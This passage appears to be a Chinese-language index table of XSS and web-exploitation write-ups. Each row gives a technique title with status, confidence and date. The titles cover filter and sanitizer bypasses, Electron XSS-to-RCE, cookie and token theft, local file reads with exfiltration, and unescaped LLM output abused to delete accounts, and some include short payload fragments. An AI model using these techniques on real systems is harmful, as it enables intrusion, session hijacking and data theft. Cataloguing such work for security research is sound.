| [Edge WebNote/blob 注入 + history API 伪造文档来源：绕过 file:// 目录限制读取本地文件（含 res:// javascript 目标 EoP 变体）](web-generic-xss-edge-webnote-blob-history-file-origin-spoof-local-file-read.md) | verified | high | 2026-11-13 |
| [Edge 打印预览上下文 UXSS：onbeforeprint 注入 javascript 伪协议 iframe，Blob 伪造 __IE_DisplayURL 打印文档读取任意站点 Cookie（CVE-2019-1030）](web-generic-xss-edge-print-preview-uxss-blob-displayurl.md) | verified | high | 2026-12-14 |
| [Edmodo bookmarklet-login 登录表单 url 参数原样回显到 hidden input value：`"/>` 闭合属性并注入 `<script>` 的反射型 XSS](web-generic-xss-edmodo-bookmarklet-login-url-hidden-input-breakout.md) | verified | high | 2026-12-17 |
| [Electron contextIsolation:false + nodeIntegration:false 仍可 RCE：XSS 钩住 String.endsWith/Function.call 窃取 __webpack_require__，经 webpack require 加载 child_process 执行命令](web-generic-xss-electron-contextisolation-webpack-require-escape.md) | verified | medium | 2026-11-12 |
| [Electron nodeIntegration:true + 渲染进程 XSS：页面脚本直接 require('child_process') 执行命令（CVE-2020-16608 Notable 编辑器为例）](web-generic-xss-electron-nodeintegration-renderer-rce.md) | verified | high | 2026-11-12 |
| [Electron preload 把 require 暴露成 window.ZxDesktop：XSS 用 File.save 任意下载落盘、System.userDataPath 拼路径后 File.open 打开执行](web-generic-xss-electron-preload-exposed-require-file-system-abuse.md) | verified | medium | 2026-11-12 |
| [Electron 客户端 XSS + preload IPC curl：file:// 读取本地 flag 并借 Bot 写回管理员简介](web-generic-xss-electron-ipc-curl-file-read-bot-cookie.md) | verified | high | 2026-11-07 |
| [Electron 嵌套窗口 webPreferences 不继承（nativeWindowOpen）：二级子窗口回落默认配置获 Node 能力 RCE（CVE-2018-15685）](web-generic-xss-electron-nested-window-webpreferences-inherit-rce.md) | verified | high | 2026-12-20 |
| [Emscripten WASM 线性内存缓冲区溢出覆写相邻「静态可信」字符串：EM_ASM 的 innerHTML 把用户输入原样渲染 → DOM XSS](web-generic-xss-emscripten-linear-memory-buffer-overflow-static-string-innerhtml.md) | verified | medium | 2026-12-19 |
| [Emscripten WASM 间接函数调用劫持：函数指针覆写为 emscripten_run_script 的导入索引，签名匹配通过运行时校验 → eval 执行任意 JS（浏览器 XSS / Node.js 服务端代码执行）](web-generic-xss-wasm-indirect-call-function-pointer-emscripten-run-script-eval.md) | verified | medium | 2026-12-19 |
| [ES6 模板字符串 XSS payload 三连改写：反引号代替引号 → 标签模板 alert`A` 去圆括号 → \u 码点转义隐藏关键字，字符串上下文用 ${} 插补](web-generic-xss-es6-template-literal-tagged-template-unicode-escape.md) | verified | high | 2026-12-22 |
| [esc_url/wp_kses_bad_protocol_once 缺分号 HTML 实体绕过：javascript&#58alert(1) 通过 URL 过滤但浏览器解码为 javascript:](web-generic-xss-wp-kses-bad-protocol-incomplete-entity-colon-bypass.md) | verified | high | 2026-12-14 |
| [ESI 注入绕过 Chrome XSS 过滤器：esi:assign 暂存 'cript' + esi:vars 服务端拼回 <script> 标签，URL 碎片与响应 token 失配不被 XSS Auditor 拦截（变体：esi:include 外域 poc.html 的 SSRF→XSS）](web-generic-xss-esi-assign-vars-tag-split-xssauditor-bypass.md) | verified | medium | 2026-12-16 |
| [eval 黑名单与长度限制绕过：Function(/ALERT/.source.toLowerCase())、数字 toString 构造 alert、location.hash 夹带载荷](web-generic-xss-eval-blacklist-length-filter-bypass.md) | verified | medium | 2026-11-14 |
| [eval(location.pathname) 路径注入 XSS：nginx 解码 %2f 造成服务端目录合法而浏览器 JS 看到非法字符，用注释/正则/除法补成合法表达式](web-generic-xss-eval-location-pathname-nginx-percent2f-js-syntax.md) | verified | high | 2026-11-15 |
| [eval(url) 的 URL/JS 多义性：data URL 的 MIME 参数段被当 JS 语句执行（`;alert(...)`），base64 载荷同时是合法 URL 与可解析 JS](web-generic-xss-eval-url-data-uri-js-syntax-polyglot.md) | verified | high | 2026-12-16 |
| [Excel 导入单元格未清洗：提取字段落入前台/后台列表渲染形成存储型 XSS](web-generic-xss-excel-import-cell-stored.md) | verified | high | 2026-11-17 |
| [ExtJS 4.2.x 组件默认 HTML 渲染 XSS：MessageBox 错误弹窗与 ComboBox displayField](web-generic-xss-extjs-messagebox-combobox-html-render.md) | verified | medium | 2026-11-07 |
| [Facebook Login SDK 代理 iframe 的 postMessage 注入 javascript 伪协议 URL：login_button 未校验 window.open 目标导致 facebook.com 域 DOM XSS 与一键账户接管](web-generic-xss-facebook-login-sdk-postmessage-javascript-url-window-open.md) | verified | high | 2026-12-09 |
| [file_get_contents(用户可控 url) 回显 + data:// 伪协议：绕过此前 htmlspecialchars 的转义，base64 载荷直接输出未转义 script 触发 XSS](web-generic-xss-data-wrapper-file-get-contents-htmlspecialchars-bypass.md) | verified | medium | 2026-12-15 |
| [filter_var(FILTER_VALIDATE_URL) 只校验 URL 语法并放行 javascript 伪协议，htmlspecialchars 过滤后 href 仍可触发 XSS](web-generic-xss-filter-var-validate-url-javascript-scheme.md) | verified | high | 2026-12-13 |
| [FineCMS 5.3.0 错误日志未过滤写入路由参数：未命中控制器的 c/m 值嵌入 404 日志，管理员查看错误日志时触发存储型 XSS](web-generic-xss-finecms-errorlog-stored-xss.md) | verified | high | 2026-11-17 |
| [Firefox 因 Location 目标端口非法（:0）不执行跳转：header('Location: ...') 同响应体里的单引号属性反射得以渲染，构成反射 XSS](web-generic-xss-firefox-redirect-invalid-port-body-render.md) | verified | medium | 2026-12-22 |
| [Flash SWF XSS 挖掘：JPEXS 反编译导出 + 危险 sink 正则扫描（getURL/navigateToURL/ExternalInterface.call/clicktag）+ flashvars 跟踪 + debug 播放器 flashlog 验证](web-generic-xss-flash-swf-jpexs-sink-regex-flashvars-trace.md) | verified | medium | 2026-12-19 |
| [Flash SWF 参数注入 XSS：sIFR getURL 与 ZeroClipboard.swf 的 arg01/arg02 ExternalInterface 注入](web-generic-xss-flash-swf-parameter-injection.md) | verified | medium | 2026-11-14 |
| [Flash/AS2-AS3 XSS 分 sink payload：getURL/navigateToURL 的 javascript: 与 data: URI、ExternalInterface.call 引号闭合逃逸、asfunction: HTML 注入](web-generic-xss-flash-as2-as3-geturl-externalinterface-asfunction-payloads.md) | verified | medium | 2026-12-19 |
| [Froala CVE-2021-28114：MathML 命名空间 + 注释吞掉 iframe 结束标签，净化器丢 math 后 img onerror 被执行](web-generic-xss-froala-cve-2021-28114-mathml-namespace-comment-mxss.md) | verified | high | 2026-11-17 |
| [getallheaders() 原样回显全部请求头的反射 XSS：用 no-cors fetch 把 payload 放进 Accept 头写入浏览器缓存，再由 iframe 二次加载同 URL 命中缓存（meta referrer=never 去掉 Referer）](web-generic-xss-getallheaders-header-echo-cache-fetch-iframe.md) | verified | medium | 2026-12-22 |
| [GIF/JavaScript polyglot：把 GIF 宽度字段设为 10799（0x2A2F，小端字节 2F 2A 即 /*）让 GIF 头开启 JS 块注释，0x3B 终止符后接 */=1; 与 JS 代码，再用 script 标签加误导 MIME 加载执行](web-generic-xss-gif-js-polyglot-width-comment-mime-mislabel.md) | verified | high | 2026-12-19 |
| [Goby 扫描器客户端 X-Powered-By 响应头 XSS：import 远程 JS 借 Electron nodeIntegration require child_process 反杀扫描主机](web-generic-xss-goby-xpoweredby-header-xss-import-node-rce.md) | verified | high | 2026-11-16 |
| [Goldmark 先查危险协议后做 HTML 实体还原：javascript&colon; 绕过 Markdown 链接过滤（CVE-2026-5160）](web-generic-xss-goldmark-markdown-entity-url-check.md) | verified | high | 2026-11-05 |
| [h3blog 后台存储型 XSS：注册用户昵称与 X-Forwarded-For 登录日志未编码，管理员查看用户/操作日志时触发](web-generic-xss-h3blog-username-xff-log-stored-xss.md) | verified | high | 2026-11-07 |
| [hidden input 的单引号属性逃逸 + IE behavior:url(?) 触发 onreadystatechange：htmlspecialchars 默认不转义单引号，token='style='behavior:url(?)'onreadystatechange='alert(1) 无交互执行 XSS](web-generic-xss-hidden-input-ent-compat-behavior-url-onreadystatechange-ie.md) | verified | medium | 2026-12-22 |
| [Host 头注入 + IE 宽松 host 解析：307 跳转到带 %2f<%2ftitle><script>...<%2fscript><!-- 的 URL，旧版 IE 把构造串带进 Host 头，Node 端把 req.headers.host 拼进 <title> 即反射 XSS](web-generic-xss-host-header-ie-lax-host-parsing-redirect-title-injection.md) | verified | medium | 2026-12-22 |
| [HPP 重复参数绕过 XSS 校验：服务端逗号拼接同名 callback 参数后反射进 script 字符串，第二个参数注入闭合引号](web-generic-xss-hpp-duplicate-callback-param-script-reflection.md) | verified | high | 2026-11-17 |
| [HTML 属性清洗循环用实时 attributes.length 边界 + removeAttribute：多属性元素最后一个属性漏删，`<iframe t onload=alert(1)>` 存活](web-generic-xss-sanitizer-live-attributes-length-removeattribute-skip.md) | verified | high | 2026-12-15 |
| [HTML 标签各语法位置的填充符 fuzz 绕过 WAF 与正则过滤](web-generic-xss-html-tag-filler-waf-regex-bypass.md) | verified | high | 2026-12-14 |
| [HTML 注释 --!> 闭合绕过：--> 被过滤或替换时用 --!> 提前结束注释注入脚本](web-generic-xss-html-comment-close-bang-bypass.md) | verified | high | 2026-11-14 |
| [HTML 转 PDF 默认未开本地文件访问：借可控输出路径做命令参数拼接或 pdfkit meta 选项注入 --enable-local-file-access，再用 XHR file:// 读服务器文件](web-generic-xss-pdf-renderer-option-injection-enable-local-file-access.md) | verified | high | 2026-12-13 |
| [htmlentities 默认 flags(ENT_COMPAT) 不转义单引号：单引号 href 属性里借未过滤的 $_GET 键名注入 onclick 事件 XSS](web-generic-xss-htmlentities-ent-compat-get-key-attribute-breakout.md) | verified | high | 2026-12-20 |
| [htmlspecialchars 默认 flags 未转义单引号导致单引号属性上下文 XSS](web-generic-xss-htmlspecialchars-single-quote-attribute.md) | verified | high | 2026-11-04 |
| [HTTP 请求头（Referer 等）回显未转义导致 XSS：隐藏 input value 属性闭合注入事件处理器](web-generic-xss-request-header-html-attribute-breakout.md) | draft | high | 2026-11-08 |
| [HttpOnly Cookie 绕过读取：同源 phpinfo 回显 Cookie 头，XSS 内 fetch 解析窃取会话（附 Apache CVE-2012-0053 超长 Cookie 400 页变体）](web-generic-xss-httponly-cookie-leak-phpinfo-apache-400.md) | verified | medium | 2026-11-13 |
| [HYBBS 前台 s 参数指向不存在的控制器/方法时错误页原样回显，svg onload 触发反射型 XSS 窃取 cookie](web-generic-xss-hybbs-s-param-error-page-reflected.md) | verified | high | 2026-11-17 |
| [IceCMS 广场存储型 XSS（CVE-2023-6466）：`<object data="data:text/html,...">` 绕过上一版关键字修复](web-generic-xss-icecms-object-data-uri-stored-xss.md) | verified | high | 2026-11-09 |
| [IE 不对 URL 查询串做 URL 编码：把 payload 放在 ? 之后原样发送，绕过“浏览器 URL 编码使尖括号变 %3c”的反射型 XSS 缓解](web-generic-xss-ie-query-string-unescaped-reflection.md) | verified | medium | 2026-12-20 |
| [IE 内容嗅探把 application/octet-stream 的响应当 HTML 渲染：响应体前 256 字节以 <html> 开头即执行内联脚本，绕过“按远程 Content-Type 白名单回传”的抓取回显页](web-generic-xss-ie-mime-sniff-octet-stream-html.md) | verified | medium | 2026-12-22 |
| [IE 解析三层编码边界（mshtml/jscript9）：实体处处解码、javascript: URL 进 IsScriptExecutableUrl 时实体已解、URL 编码随后解、script 原文交 DefaultCompile；事件属性被包成 function onclick(event){...} 只解实体](web-generic-xss-ie-mshtml-jscript9-decode-boundary-inline-event-wrapper.md) | verified | medium | 2026-12-22 |
| [IE/嵌入 WebBrowser 下的 XSS to RCE：ActiveXObject('WScript.Shell').Run 执行系统命令，String.fromCharCode 变形规避关键字](web-generic-xss-ie-activex-wscript-shell-command-execution.md) | verified | medium | 2026-11-17 |
| [iframe src 拼接白名单第三方域：转打第三方登录页 javascript: 重定向 DOM XSS，HTML 实体冒号与八进制点绕过 WAF](web-generic-xss-iframe-thirdparty-host-js-redirect-dom-xss.md) | verified | medium | 2026-12-17 |
| [iframe 参数注入：ParamUrl 任意 URL/本地文件嵌入，ParamWidth 属性闭合注脚本](web-generic-xss-bwapp-iframe-param-injection.md) | verified | medium | 2026-11-14 |
| [iframe.srcdoc 拼接用户 HTML：srcdoc 继承父源，内联脚本读取同源 Cookie](web-generic-xss-iframe-srcdoc-user-html.md) | verified | high | 2026-11-07 |
| [img 属性注入存储型 XSS 读取 localStorage 中的 Bearer Token 并带外接管后台](web-generic-xss-img-attr-injection-localstorage-token-exfil.md) | verified | high | 2026-11-17 |
| [InfluxDB Flux 注入错误回显 XSS：die(msg) 把 HTML 塞进 text/html 错误响应](web-generic-xss-influxdb-flux-error-die-html.md) | verified | high | 2026-11-12 |
| [inxedu 前台提问 title/content 未过滤存储：问题详情页原样输出触发存储型 XSS](web-generic-xss-inxedu-question-title-content-stored.md) | verified | high | 2026-11-12 |
| [Java 格式化字符串注入：name 参数带 %s 触发 String.format，未转义的 TimeZone id 经 Calendar.toString 拼入响应导致反射 XSS](web-generic-xss-java-format-string-unescaped-object-field-timezone-id.md) | verified | high | 2026-12-14 |
| [JavaScript 代码上下文注入：字符串闭合、表达式位置与模板字符串插槽](web-generic-xss-javascript-context-injection.md) | verified | high | 2026-11-05 |
| [javascript 伪协议 URL 字符过滤绕过：throw onerror=alert 无括号调用 + toString 覆写与 window 字符串化隐式转换](web-generic-xss-javascript-url-char-filter-throw-onerror-tostring.md) | verified | high | 2026-11-14 |
| [javascript: URI 行为细节：%27 百分号解码嵌入引号逃逸字符串 + Firefox 用未定义变量 ;q 抛错中止执行后导航](web-generic-xss-javascript-uri-percent-decode-quote-firefox-nav-halt.md) | verified | high | 2026-12-19 |
| [JEESNS 1.3 微博评论存储型 XSS（CVE-2018-19178）：XssHttpServletRequestWrapper 事件关键字黑名单大小写绕过与 object data URI 绕过](web-generic-xss-jeesns-cleanxss-case-blacklist-bypass.md) | verified | high | 2026-12-14 |
| [jfinal cms 个人资料 realname 入库后由 Beetl 模板 ${user.realname} 原样输出：默认不转义的存储型 XSS](web-generic-xss-jfinalcms-profile-realname-beetl-unescaped-default.md) | verified | high | 2026-11-08 |
| [JFinalCMS 前台留言 getModel 未过滤存储，后台审核时触发存储型 XSS](web-generic-xss-jfinalcms-guestbook-getmodel-stored-admin-review.md) | verified | high | 2026-11-12 |
| [JFinalCMS 后台登录页 getPara 参数经 Enjoy 模板未转义输出导致反射型 XSS](web-generic-xss-jfinalcms-login-enjoy-getpara-reflected.md) | verified | high | 2026-11-12 |
| [jQuery $() 选择器字符串注入：:contains() 参数内嵌 HTML 在 hashchange 时创建元素触发 DOM XSS](web-generic-xss-jquery-selector-contains-hashchange-dom-xss.md) | verified | high | 2026-11-14 |
| [jQuery HTML 字符串拼 iframe 的 DOM-XSS：URL 可控内容拼入 iframe src 属性，双引号逃逸注入 onload](web-generic-xss-jquery-iframe-html-string-attr-breakout-dom-xss.md) | verified | high | 2026-12-19 |
| [jQuery html()/htmlPrefilter 自闭合标签重解析 XSS（CVE-2020-11022/11023）：style/option 嵌套载荷经改写后逃逸出 rawtext 执行](web-generic-xss-jquery-htmlprefilter-self-closing-reparse.md) | verified | medium | 2026-12-10 |
| [jQuery 动态方法名注入：URL 参数控制 $(sel)[x]($(sel)[y]())，text() 解码实体后 html() 重新解析触发 XSS（xsstest2）](web-generic-xss-jquery-dynamic-method-name-text-html-reparse.md) | verified | high | 2026-11-15 |
| [jQuery 选择器 DOM polyglot XSS：反斜杠转义构造合法 CSS 选择器兼 HTML 片段，iframe srcdoc 执行脚本](web-generic-xss-jquery-selector-polyglot-attribute-escape-dom-xss.md) | verified | high | 2026-11-17 |
| [JS Unicode 转义的作用域边界：\u 只适用于标识符与字符串/正则/模板字面量，不能拼标点或数字，\u000a 在字符串内合法（XSS payload 编码判定）](web-generic-xss-js-unicode-escape-scope-identifier-string-only.md) | verified | high | 2026-12-15 |
| [JS 动态 create* 方法选 createComment 注释节点：innerHTML 输出 `<!-->` 空注释突然闭合，注入 script](web-generic-xss-dynamic-create-method-createcomment-abrupt-comment-close.md) | verified | high | 2026-12-15 |
| [JS 单行注释 // 内反射且 \r\n 被过滤：用 U+2028/U+2029 行分隔符提前终止 // 注释写出代码，--> 注释掉残余](web-generic-xss-u2028-line-separator-break-single-line-comment.md) | verified | high | 2026-12-17 |
| [JS 字符串上下文 HTML 转义遗漏反斜杠：`\x3c` 十六进制转义经 JS 解析进 innerHTML 执行](web-generic-xss-html-escape-backslash-js-string-hex-escape-bypass.md) | verified | high | 2026-12-15 |
| [JS 字符串上下文单引号被服务端用反斜杠转义：payload 前置一个 \ 与转义符组成 \\ 吃掉转义，闭合 console.log 字符串执行 XSS](web-generic-xss-js-string-backslash-escape-escape-quote.md) | verified | medium | 2026-12-18 |
| [JS 字符黑名单下重建 alert/constructor：数组方法 constructor 取 Function、八进制/十六进制转义与双写、从内置字符串摘字符](web-generic-xss-char-filter-constructor-function-escape-double-write-native-string.md) | verified | high | 2026-12-15 |
| [JS 正则点号不匹配行终止符：注入 U+2028/U+2029 截断贪婪匹配，绕过问号前缀过滤实现路径参数注入 XSS](web-generic-xss-js-regex-dot-line-terminator-u2028-u2029-filter-bypass.md) | verified | medium | 2026-11-15 |
| [JS 跳转 location.href 拼接可控 URL 的 DOM XSS：用 </script><script src=同源 JSONP?callback=...> 逃出 script 块，执行任意 JS 读取 document.cookie 外带](web-generic-xss-location-href-script-breakout-jsonp-callback-cookie.md) | verified | medium | 2026-12-22 |
| [JSON 只转义引号未转义反斜杠配合 eval 消费导致代码注入](web-generic-xss-json-eval-backslash-escape.md) | verified | high | 2026-11-05 |
| [JSON-eval 安全正则绕过：self 属性赋值 valueOf，eval 求值与字符串拼接两次隐式调用触发函数](web-generic-xss-json-eval-regex-valueof-self-function-call.md) | verified | high | 2026-12-15 |
| [JSONP 回调参数可控且响应为 text/html：callback 注入 SVG 事件形成反射 XSS](web-generic-xss-jsonp-callback-html-content-type-reflected-xss.md) | verified | high | 2026-11-08 |
| [JSP 仅对部分变量做 ESAPI HTML 编码：customClass 原样拼进 div 属性，双引号闭合属性注入 script](web-generic-xss-esapi-partial-encode-attribute-customclass-breakout.md) | verified | high | 2026-12-14 |
| [JSP 商城个人资料字段（customer.street 收货地址）服务端无任何 XSS 过滤：edit_SysUser.jsp / SysUserAction.save 原样入库，前台个人资料页与后台页面直接输出触发存储型 XSS](web-generic-xss-jsp-profile-field-unfiltered-stored-street.md) | verified | high | 2026-12-21 |
| [JSPGOU 单店版前台「商品咨询」存储型 XSS：payload 读 localStorage 的 sessionKey 外带——该系统 Cookie 形同虚设，sessionKey 才是会话凭据](web-generic-xss-jspgou-product-consultation-stored-localstorage-sessionkey-theft.md) | verified | medium | 2026-12-17 |
| [jspxcms 评论存储型 XSS：评论列表模板 escape 转义，个人空间评论包含页未转义](web-generic-xss-jspxcms-comment-space-template-unescaped.md) | verified | high | 2026-11-16 |
| [JustHTML Raw-text 元素原样序列化：style 内 </style> 突破导致 mXSS（GHSA-qvc2-mg72-jjhx）](web-generic-xss-justhtml-rawtext-style-serialization-mxss.md) | verified | high | 2026-11-05 |
| [JWT 自定义 claim 注入 CSP report-uri：补写 script-src/connect-src 绕过默认 CSP](web-generic-xss-csp-report-uri-claim-injection.md) | verified | high | 2026-11-05 |
| [KKCMS wx_api.php 微信回调 valid() 直出 echostr：TOKEN 为空时用 sha1('') 伪造签名触发反射型 XSS](web-generic-xss-kkcms-wx-api-echostr-empty-token-signature.md) | verified | medium | 2026-11-15 |
| [KKCMS 分页链接生成未编码：m/page/cat/area 参数经 getpageHtml 拼进 <a href> 造成反射型 XSS](web-generic-xss-kkcms-getpagehtml-pagination-href-reflected.md) | verified | high | 2026-12-13 |
| [KKCMS 留言板与友链存储型 XSS：仅 addslashes + 要求含汉字的弱校验，前台模板与后台管理页均原样输出](web-generic-xss-kkcms-book-youlian-stored-front-admin.md) | verified | high | 2026-12-13 |
| [LiveZilla mobile/index.php 把 Accept-Language 头反射进 JS：$language 未过滤 echo 进 detectedLanguage 变量导致 XSS](web-generic-xss-livezilla-mobile-accept-language-header.md) | verified | medium | 2026-12-15 |
| [LiveZilla ticket.php 的 $subject 未经转义替换 <!--subject--> 模板占位符：工单主题 XSS](web-generic-xss-livezilla-ticket-subject-placeholder.md) | verified | medium | 2026-12-15 |
| [LiveZilla 访客聊天消息存储型 XSS：管理员在聊天窗口 Create Ticket 时消息未转义渲染，8.0.1.1 补丁不完整至 8.0.1.2 以 htmlEntities 修复](web-generic-xss-livezilla-chat-create-ticket-stored.md) | verified | medium | 2026-12-15 |
| [LLM 输出未转义渲染商品评论触发存储型 XSS：绕过评论展示路径防护删除用户账户](web-generic-xss-llm-insecure-output-handling-product-review-account-deletion.md) | verified | high | 2026-11-07 |
| [location.hash 二次读取的 TOCTOU XSS：先用白名单值过校验，再借 iframe onload 在 setTimeout 回调前把 hash 换成 javascript: 伪协议](web-generic-xss-hash-double-read-toctou-iframe-onload.md) | verified | high | 2026-12-14 |
| [lxml_html_clean 先删反斜杠再匹配 @import：CSS Unicode 转义 @\69mport 绕过清理器（CVE-2026-28348）](web-generic-xss-lxml-html-clean-css-unicode-escape-import.md) | verified | medium | 2026-11-05 |
| [LyLme Spage apply/index.php url 参数反射型 XSS：get_head() 把 Content-Type 覆盖回 text/html，json_encode 只转义斜杠](web-generic-xss-lylme-apply-url-contenttype-override.md) | verified | high | 2026-11-11 |
| [LyLme Spage 收录申请 icon 字段存储型 XSS：strip_tags/addslashes 后在后台审核页属性逃逸注入 onload](web-generic-xss-lylme-apply-icon-attribute-breakout.md) | verified | high | 2026-11-11 |
| [Magento 后台 Widget 表单 widget_target_id 内联 script 注入 XSS：用 `")});` 闭合函数 + `<!--` 注释余下脚本，再插入 `function require()` 劫持首句 require 调用执行任意 JS（2.1<2.1.16 / 2.2<2.2.7）](web-generic-xss-magento-admin-widget-target-id-script-injection-require-hijack.md) | verified | high | 2026-12-18 |
| [Markdown 查看器的存储型 XSS 当作同源代理：读取 PHP 源码与 .htpasswd，破解后 SSH 立足](web-generic-xss-markdown-viewer-lfi-htpasswd-ssh.md) | verified | medium | 2026-11-08 |
| [Markdown 渲染 XSS：iframe javascript://%0a 换行绕过 URL 过滤，配合 embed/audio 等少见标签探测](web-generic-xss-markdown-iframe-javascript-scheme-newline.md) | verified | medium | 2026-11-10 |
| [Markdown 渲染 XSS：图片语法 `![alt](src)` 的 URL 未做 HTML 属性转义，双引号闭合 src 注入 onerror/onload；链接语法目标可直接放 javascript: 伪协议](web-generic-xss-markdown-image-url-attribute-breakout.md) | verified | high | 2026-12-17 |
| [Marked 清洗后再经 node-html-parser 重解析的 mXSS——畸形标签/控制字符令 sanitize-html 放行的内容在浏览器重新变成可执行 HTML](web-generic-xss-marked-sanitize-html-node-html-parser-mxss.md) | verified | medium | 2026-11-16 |
| [MaxSite CMS 上传插件缺权限校验：低权限用户上传 HTML 同源读取管理员页面](web-generic-xss-maxsite-upload-missing-authz-admin-page-exfil.md) | verified | high | 2026-11-06 |
| [MDwiki v0.6.2 DOM XSS：location.hash 被当作 ajax 拉取的 URL（#!http://…），攻击者页面加 Access-Control-Allow-Origin:* 即可跨域取回内容，经 marked 渲染后由 jQuery .html() 插入页面执行脚本](web-generic-xss-mdwiki-hash-url-ajax-cors-marked-html-dom-xss.md) | verified | high | 2026-12-22 |
| [meta CSP 悬空标记绕过：title 提前闭合 + 未闭合 img 属性吞掉 CSP meta](web-generic-xss-meta-csp-dangling-markup-bypass.md) | verified | high | 2026-11-07 |
| [MetInfo 6.1.3 变量覆盖 $url_array → login_check 写入 authcode 加密的 met_adminfile 配置 → 后台安全页未转义输出 value 的存储型 XSS 盗管理员 cookie](web-generic-xss-metinfo-var-overwrite-url-array-met-adminfile-stored-xss.md) | verified | high | 2026-12-17 |
| [MicroStrategy Web SDK UploadFileTask 把上传文件内容未编码回显：HTML 表单把文本字段伪装成上传文件跨域提交，响应在目标域执行反射型 XSS](web-generic-xss-microstrategy-uploadfile-task-content-xss.md) | verified | medium | 2026-11-22 |
| [MicroStrategy wikiScrapper 任务按 searchString 抓取外部网页并原样渲染：攻击者托管含 wikitable 的恶意页面触发目标域反射型 XSS](web-generic-xss-wikiscrapper-url-fetch-render-reflected.md) | verified | high | 2026-11-22 |
| [Moodle self-XSS 放大为管理员 RCE：仪表板任意 HTML 块 + 登录 CSRF（或管理员 Log in as 模拟）把受害者引入攻击者仪表板，再借 path=/my/ 双会话 Cookie 以管理员会话上传恶意插件](web-generic-xss-self-xss-dashboard-login-csrf-path-cookie-admin-rce.md) | verified | medium | 2026-12-16 |
| [MWeb for macOS 打开恶意 Markdown：KHTML 引擎不拦 script，file:// 源下同步 XHR 读 /etc/passwd 并 base64 表单外带](web-generic-xss-mweb-khtml-markdown-script-xhr-file-read-exfil.md) | verified | high | 2026-12-17 |
| [MyBB <= 1.8.20 的 [video] bbcode 先转 iframe、其余 bbcode 后展开：urldecode 绕过嵌套正则，在 src 属性里注入 [url] 引入双引号闭合属性并注入 onload → 私信/帖子的存储型 XSS](web-generic-xss-mybb-video-bbcode-urldecode-order-attribute-injection.md) | verified | medium | 2026-12-15 |
| [newbee-mall 商品详情 goodsDetailContent 原样渲染：后台富文本注入形成前台存储型 XSS](web-generic-xss-newbeemall-goods-detail-stored.md) | verified | high | 2026-11-05 |
| [NewBeeMall 后台 th:utext 未转义多字段存储型 XSS：商品信息/订单收件人信息/首页配置跳转链接](web-generic-xss-newbeemall-admin-thymeleaf-utext-fields.md) | verified | high | 2026-11-13 |
| [Nginx add_header 继承被 location 内任意 add_header 覆盖清空：父块 X-Frame-Options/CSP 安全头在子块静默丢失，XSS 防护失效直接执行](web-generic-xss-nginx-add-header-location-override-security-headers-lost.md) | verified | high | 2026-12-16 |
| [Nginx proxy_pass 带尾斜杠重编码不全：路径中 URL 编码的 XSS Payload 被还原为尖括号/引号直抵后端反射](web-generic-xss-nginx-proxy-pass-trailing-slash-uri-reencode-xss.md) | verified | medium | 2026-12-17 |
| [Node 实现的 XSS Bot（zombie）中页面脚本逃逸到宿主进程：this.constructor.constructor 取 global.process，mainModule._load 加载 child_process 执行命令](web-generic-xss-node-bot-zombie-constructor-process-rce.md) | verified | high | 2026-11-12 |
| [noscript scripting 开关解析差异 mXSS：DOMPurify/Closure 用 template（禁用脚本）解析净化时 </noscript> 仅作 title 属性文本，启用脚本的 div.innerHTML 重解析提前闭合 noscript 复活 img onerror](web-generic-xss-noscript-template-scripting-flag-mxss.md) | verified | high | 2026-12-16 |
| [O2OA REST 设计器/配置接口批量存储型 XSS：无输出编码与无全局 XSS Filter](web-generic-xss-o2oa-rest-designer-mass-stored-xss.md) | verified | high | 2026-11-05 |
| [oasys OA 多处存储型 XSS：部门/用户/便签/笔记/文件管理写入无过滤，部门名与便签标题即可触发](web-generic-xss-oasys-stored-multi-endpoint.md) | verified | high | 2026-11-14 |
| [oEmbed provider 校验只信响应内容：自建代理转发白名单视频页并改写播放器 URL，Embed.ly 按 schema 信任后在博文持久化注入攻击者 iframe 钓鱼](web-generic-xss-oembed-provider-proxy-rewrite-stored-iframe-phishing.md) | verified | high | 2026-12-18 |
| [OFCMS 评论接口 comment_content 未过滤入库：新闻页渲染未转义导致存储型 XSS](web-generic-xss-ofcms-comment-content-stored.md) | verified | high | 2026-11-15 |
| [oidauth/prompt 的 base 参数是 URL 且未校验 scheme：替换为 javascript: 伪协议即反射型 XSS（点击链接触发，可叠加点击劫持），同款组件横向分布于多个子域名](web-generic-xss-oidauth-prompt-base-javascript-scheme.md) | verified | medium | 2026-12-17 |
| [Open Graph og:video 标签未验证：自建页面声明 og:type=video，LinkedIn 文章嵌入器按视频播放器加载攻击者页面（存储型 iframe 钓鱼）](web-generic-xss-opengraph-og-video-embed-trust-stored-iframe-phishing.md) | verified | high | 2026-12-18 |
| [Open Graph og:video 视频嵌入存储型 XSS：og:video:secure_url 进 MediaElement 播放器，FlashMediaElement.swf 以 setTimeout 二次求值 log("[VIDEO_URL]") 且浏览器对 URL 双引号编码不同（Chrome≤64、IE/Edge、Safari 的 fragment 不编码）→ 注入；无 Flash 时 ogVideoUrl 直接拼 innerHTML（iframe src 属性逃逸、错误提示 a href、Silverlight initParams 逗号注入 id）](web-generic-xss-opengraph-og-video-mediaelement-ogvideourl-stored.md) | verified | high | 2026-12-21 |
| [opener.location 的时序同源化绕过：先让 opener 跳到目标源，再回写 javascript: URL 触发 XSS](web-generic-xss-opener-location-javascript-uri-timing-bypass.md) | verified | medium | 2026-11-15 |
| [OTCMS（网钛CMS）多处反射型 XSS：HrefEnd backURL、SendPhoneForm type、ProvCity idName 与 apiRun mode 未过滤直接回显](web-generic-xss-otcms-multi-endpoint-reflected.md) | verified | high | 2026-11-12 |
| [OurPHPCMS 前台 JSONP 回调反射 XSS：QUERY_STRING 经 explode('-') 决定模板分支，jsoncallback 未转义直出（wap/user 三处）](web-generic-xss-ourphpcms-query-string-temptype-jsoncallback-reflected.md) | verified | high | 2026-11-14 |
| [PC 客户端 XSS 借 showSaveFilePicker 写伪装 update.bat 诱导用户执行获得代码执行](desktop-client-xss-showsavefilepicker-bat-rce.md) | verified | high | 2026-11-08 |
| [PDF 内嵌 JavaScript 配合上传后内联预览触发 XSS](web-generic-xss-pdf-javascript-inline-preview.md) | verified | medium | 2026-11-05 |
| [PhantomJS 图片渲染服务参数 HTML 注入：onerror+document.write 绕过渲染竞态，在 file:// 上下文经 XHR 读本地文件（/etc/passwd 等）并 base64 外带](web-generic-xss-phantomjs-image-render-html-injection-file-read-exfil.md) | verified | high | 2026-12-22 |
